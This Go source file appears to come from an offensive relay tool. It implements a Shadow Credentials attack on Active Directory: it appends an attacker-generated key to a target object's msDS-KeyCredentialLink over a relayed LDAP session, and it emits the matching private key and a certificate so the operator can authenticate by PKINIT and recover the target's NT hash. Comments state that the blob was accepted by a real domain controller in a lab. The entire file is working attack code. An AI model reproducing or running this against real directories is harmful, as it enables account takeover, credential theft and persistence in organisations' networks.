package relay

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/binary"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"math/big"
	"strings"
	"time"
)

// Shadow-Credentials relay action (MS-ADTS 2.2.20 KeyCredentialLink).
//
// Once bound as the victim (via the relayed Kerberos AP-REQ or NTLM), we append
// an attacker-generated key to the target object's msDS-KeyCredentialLink. The
// operator then PKINIT-authenticates as that object with the matching private
// key and UnPAC-the-hash to recover its NT hash — the standard "Whisker" flow.
//
// HONESTY:
//   - VERIFIABLE (KAT): the BCRYPT_RSAPUBLICKEY encoding, the KEYCREDENTIALLINK
//     blob layout (Version, KeyID=SHA256(material), KeyHash=SHA256(tail), the
//     entry ordering + FILETIME stamps), and the DN-With-Binary attribute value.
//   - E2E-VERIFIED against real AD (GOAD, E2E Test 12 Nachtrag): a real winterfell
//     DC ACCEPTED this blob as an 897-byte DN-With-Binary msDS-KeyCredentialLink
//     value (value_count=1, verified then cleaned) — so the blob is DC-valid, not
//     just KAT-valid. HONEST FINDING: a machine account CANNOT self-write its own
//     msDS-KeyCredentialLink (default INSUFF_ACCESS) — this write needs a principal
//     with write access to the target object (the E2E proof used such a ticket).
//   - REST-GAP: we APPEND (add) our key rather than list+merge — a one-shot relay
//     has no LDAP search leg to read existing keys, so pre-existing shadow creds
//     are left intact (add, never replace/wipe — quieter and non-destructive).
//     PKINIT itself happens operator-side with the emitted private key (we export
//     PEM; combine with the emitted self-signed cert via openssl for a PFX, or
//     feed the key straight to gettgtpkinit/PKINITtools).

// KeyCredentialLink entry identifiers (MS-ADTS 2.2.20.6 / DSInternals).
const (
	kclKeyID           byte   = 0x01 // SHA256(KeyMaterial)
	kclKeyHash         byte   = 0x02 // SHA256(all entries after this one)
	kclKeyMaterial     byte   = 0x03 // BCRYPT_RSAPUBLICKEY
	kclKeyUsage        byte   = 0x04 // 0x01 = NGC
	kclKeySource       byte   = 0x05 // 0x00 = AD
	kclDeviceID        byte   = 0x06 // 16-byte GUID
	kclCustomKeyInfo   byte   = 0x07 // {Version, Flags}
	kclLastLogonTime   byte   = 0x08 // FILETIME
	kclKeyCreateTime   byte   = 0x09 // FILETIME
	kclVersion2        uint32 = 0x00000200
	kclKeyUsageNGC     byte   = 0x01
	kclKeySourceAD     byte   = 0x00
	bcryptRSAPublic           = "RSA1"
	filetimeEpochDelta int64  = 116444736000000000 // 100ns intervals 1601→1970
)

// bcryptRSAPublicKey encodes an RSA public key as a BCRYPT_RSAPUBLICKEY blob
// (bcrypt.h BCRYPT_RSAKEY_BLOB header + PublicExponent + Modulus), which is the
// key-material form Windows expects inside a KeyCredentialLink.
func bcryptRSAPublicKey(pub *rsa.PublicKey) []byte {
	exp := big.NewInt(int64(pub.E)).Bytes() // big-endian, minimal
	mod := pub.N.Bytes()                    // big-endian, minimal
	out := make([]byte, 0, 24+len(exp)+len(mod))
	out = append(out, []byte(bcryptRSAPublic)...) // Magic "RSA1"
	out = appendU32(out, uint32(pub.N.BitLen()))  // BitLength
	out = appendU32(out, uint32(len(exp)))        // cbPublicExp
	out = appendU32(out, uint32(len(mod)))        // cbModulus
	out = appendU32(out, 0)                       // cbPrime1
	out = appendU32(out, 0)                       // cbPrime2
	out = append(out, exp...)
	out = append(out, mod...)
	return out
}

// kclEntry serialises one KeyCredentialLink entry: USHORT length(value, LE) |
// UCHAR identifier | value.
func kclEntry(id byte, value []byte) []byte {
	out := make([]byte, 0, 3+len(value))
	var l [2]byte
	binary.LittleEndian.PutUint16(l[:], uint16(len(value)))
	out = append(out, l[0], l[1], id)
	return append(out, value...)
}

// toFILETIME converts a Go time to a Windows FILETIME (little-endian uint64,
// 100ns intervals since 1601-01-01).
func toFILETIME(t time.Time) []byte {
	ft := uint64(t.UnixNano()/100 + filetimeEpochDelta)
	var b [8]byte
	binary.LittleEndian.PutUint64(b[:], ft)
	return b[:]
}

// buildKeyCredentialBlob assembles the KEYCREDENTIALLINK_BLOB for the given RSA
// public key, device GUID and creation time. KeyID = SHA256(keyMaterial); KeyHash
// = SHA256 over the serialised entries that FOLLOW the KeyHash entry.
func buildKeyCredentialBlob(pub *rsa.PublicKey, deviceID [16]byte, created time.Time) []byte {
	material := bcryptRSAPublicKey(pub)
	keyID := sha256.Sum256(material)

	ft := toFILETIME(created)
	// Entries after KeyHash, in canonical order.
	tail := concat(
		kclEntry(kclKeyMaterial, material),
		kclEntry(kclKeyUsage, []byte{kclKeyUsageNGC}),
		kclEntry(kclKeySource, []byte{kclKeySourceAD}),
		kclEntry(kclDeviceID, deviceID[:]),
		kclEntry(kclCustomKeyInfo, []byte{0x01, 0x00}), // Version 1, no flags
		kclEntry(kclLastLogonTime, ft),
		kclEntry(kclKeyCreateTime, ft),
	)
	keyHash := sha256.Sum256(tail)

	var ver [4]byte
	binary.LittleEndian.PutUint32(ver[:], kclVersion2)
	blob := concat(
		ver[:],
		kclEntry(kclKeyID, keyID[:]),
		kclEntry(kclKeyHash, keyHash[:]),
		tail,
	)
	return blob
}

// dnWithBinary formats a DN-With-Binary (2.5.5.7) LDAP string value:
// "B:<hex-char-count>:<hex>:<DN>".
func dnWithBinary(blob []byte, dn string) string {
	h := hex.EncodeToString(blob)
	return fmt.Sprintf("B:%d:%s:%s", len(h), strings.ToUpper(h), dn)
}

// shadowCredAction appends an attacker key to msDS-KeyCredentialLink on objectDN.
type shadowCredAction struct {
	objectDN string
	value    string // the DN-With-Binary attribute value
	deviceID string
}

// ShadowCredResult carries the operator-side material needed to PKINIT after the
// relay has written the key. The private key never touches the target.
type ShadowCredResult struct {
	Action        ldapAction
	DeviceID      string // GUID of the injected key credential
	PrivateKeyPEM string // PKCS#8 RSA private key (for gettgtpkinit / openssl PFX)
	CertPEM       string // self-signed cert bound to the key (for PFX assembly)
	ObjectDN      string
}

// NewShadowCredAction generates a fresh RSA-2048 key + device GUID, builds the
// KeyCredentialLink add-write for objectDN, and returns the action together with
// the private material the operator needs to PKINIT as the target. The private
// key is only ever returned here — it is never sent to the target.
func NewShadowCredAction(objectDN string) (*ShadowCredResult, error) {
	if strings.TrimSpace(objectDN) == "" {
		return nil, fmt.Errorf("relay: shadow-cred needs a target object DN")
	}
	priv, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return nil, fmt.Errorf("relay: shadow-cred keygen: %w", err)
	}
	var deviceID [16]byte
	if _, err := rand.Read(deviceID[:]); err != nil {
		return nil, fmt.Errorf("relay: shadow-cred deviceID: %w", err)
	}
	return newShadowCredResult(objectDN, priv, deviceID, time.Now())
}

// newShadowCredResult is the deterministic core (injected key/GUID/time) so the
// blob layout is KAT-testable.
func newShadowCredResult(objectDN string, priv *rsa.PrivateKey, deviceID [16]byte, created time.Time) (*ShadowCredResult, error) {
	blob := buildKeyCredentialBlob(&priv.PublicKey, deviceID, created)
	act := &shadowCredAction{
		objectDN: objectDN,
		value:    dnWithBinary(blob, objectDN),
		deviceID: formatGUID(deviceID),
	}

	keyDER, err := x509.MarshalPKCS8PrivateKey(priv)
	if err != nil {
		return nil, fmt.Errorf("relay: shadow-cred marshal key: %w", err)
	}
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER})

	certPEM, err := selfSignedCert(priv, objectDN, created)
	if err != nil {
		return nil, err
	}
	return &ShadowCredResult{
		Action:        act,
		DeviceID:      act.deviceID,
		PrivateKeyPEM: string(keyPEM),
		CertPEM:       certPEM,
		ObjectDN:      objectDN,
	}, nil
}

// selfSignedCert binds the key to a self-signed cert so the operator can build a
// PFX (openssl pkcs12 -export) for PKINIT tooling that wants a certificate.
func selfSignedCert(priv *rsa.PrivateKey, cn string, notBefore time.Time) (string, error) {
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(1),
		Subject:      pkix.Name{CommonName: cn},
		NotBefore:    notBefore,
		NotAfter:     notBefore.Add(365 * 24 * time.Hour),
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &priv.PublicKey, priv)
	if err != nil {
		return "", fmt.Errorf("relay: shadow-cred self-sign: %w", err)
	}
	return string(pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})), nil
}

// formatGUID renders a 16-byte GUID in the mixed-endian Windows string form.
func formatGUID(g [16]byte) string {
	return fmt.Sprintf("%02x%02x%02x%02x-%02x%02x-%02x%02x-%02x%02x-%02x%02x%02x%02x%02x%02x",
		g[3], g[2], g[1], g[0], g[5], g[4], g[7], g[6],
		g[8], g[9], g[10], g[11], g[12], g[13], g[14], g[15])
}

func (a *shadowCredAction) Name() string { return "shadowcred" }

func (a *shadowCredAction) Build(msgID int) []byte {
	attrType := berOctet([]byte("msDS-KeyCredentialLink"))
	vals := derTLV(0x31, berOctet([]byte(a.value)))        // SET OF value
	partial := derTLV(0x30, append(attrType, vals...))     // PartialAttribute
	change := derTLV(0x30, append(berEnum(0), partial...)) // operation add(0)
	changes := derTLV(0x30, change)                        // SEQUENCE OF change
	op := derTLV(tagModifyRequest, append(berOctet([]byte(a.objectDN)), changes...))
	return derTLV(0x30, append(berInt(msgID), op...))
}

func (a *shadowCredAction) Success() string {
	return fmt.Sprintf("Shadow-Credentials written: msDS-KeyCredentialLink on %s now carries attacker key (deviceId %s) — PKINIT with the emitted private key", a.objectDN, a.deviceID)
}
